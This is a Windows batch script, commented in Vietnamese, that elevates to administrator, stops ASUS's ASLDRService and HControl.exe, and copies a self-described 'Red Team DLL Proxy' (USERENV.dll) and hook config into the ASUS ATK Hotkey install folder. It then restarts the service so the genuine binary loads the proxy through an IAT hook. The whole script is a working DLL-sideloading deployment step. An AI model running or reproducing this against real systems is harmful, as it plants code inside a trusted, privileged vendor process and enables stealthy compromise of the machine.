@echo off
>nul 2>&1 "%SYSTEMROOT%\system32\cacls.exe" "%SYSTEMROOT%\system32\config\system"
if '%errorlevel%' NEQ '0' (
    echo Dang yeu cau quyen Administrator...
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)
cd /d "%~dp0"

set "TARGET_DIR=C:\Program Files (x86)\ASUS\ATK Package\ATK Hotkey"

if not exist "%~dp0USERENV.dll" (
    echo [!] Chua co USERENV.dll. Hay chay build_proxy.bat truoc!
    pause
    exit /b 1
)

echo [*] 1. Tam dung ASLDRService va HControl.exe...
net stop ASLDRService >nul 2>&1
taskkill /F /IM HControl.exe >nul 2>&1
timeout /t 1 /nobreak >nul

if exist "%TARGET_DIR%\HControl.exe.orig" (
    echo [+] 2. Khoi phuc HControl.exe ve nguyen ban goc 100%%...
    copy /Y "%TARGET_DIR%\HControl.exe.orig" "%TARGET_DIR%\HControl.exe" >nul
)

echo [+] 3. Cai dat Red Team DLL Proxy (USERENV.dll) + HControlHook.ini...
copy /Y "%~dp0USERENV.dll" "%TARGET_DIR%\USERENV.dll" >nul
copy /Y "%~dp0HControlHook.ini" "%TARGET_DIR%\HControlHook.ini" >nul

echo [*] 4. Khoi dong lai ASLDRService...
net start ASLDRService >nul 2>&1
timeout /t 2 /nobreak >nul

echo [*] 5. Kiem tra trang thai HControl.exe...
tasklist /FI "IMAGENAME eq HControl.exe"
echo.
echo [OK] Hoan tat! HControl.exe nguyen ban dang chay voi IAT Hook qua USERENV.dll!
pause
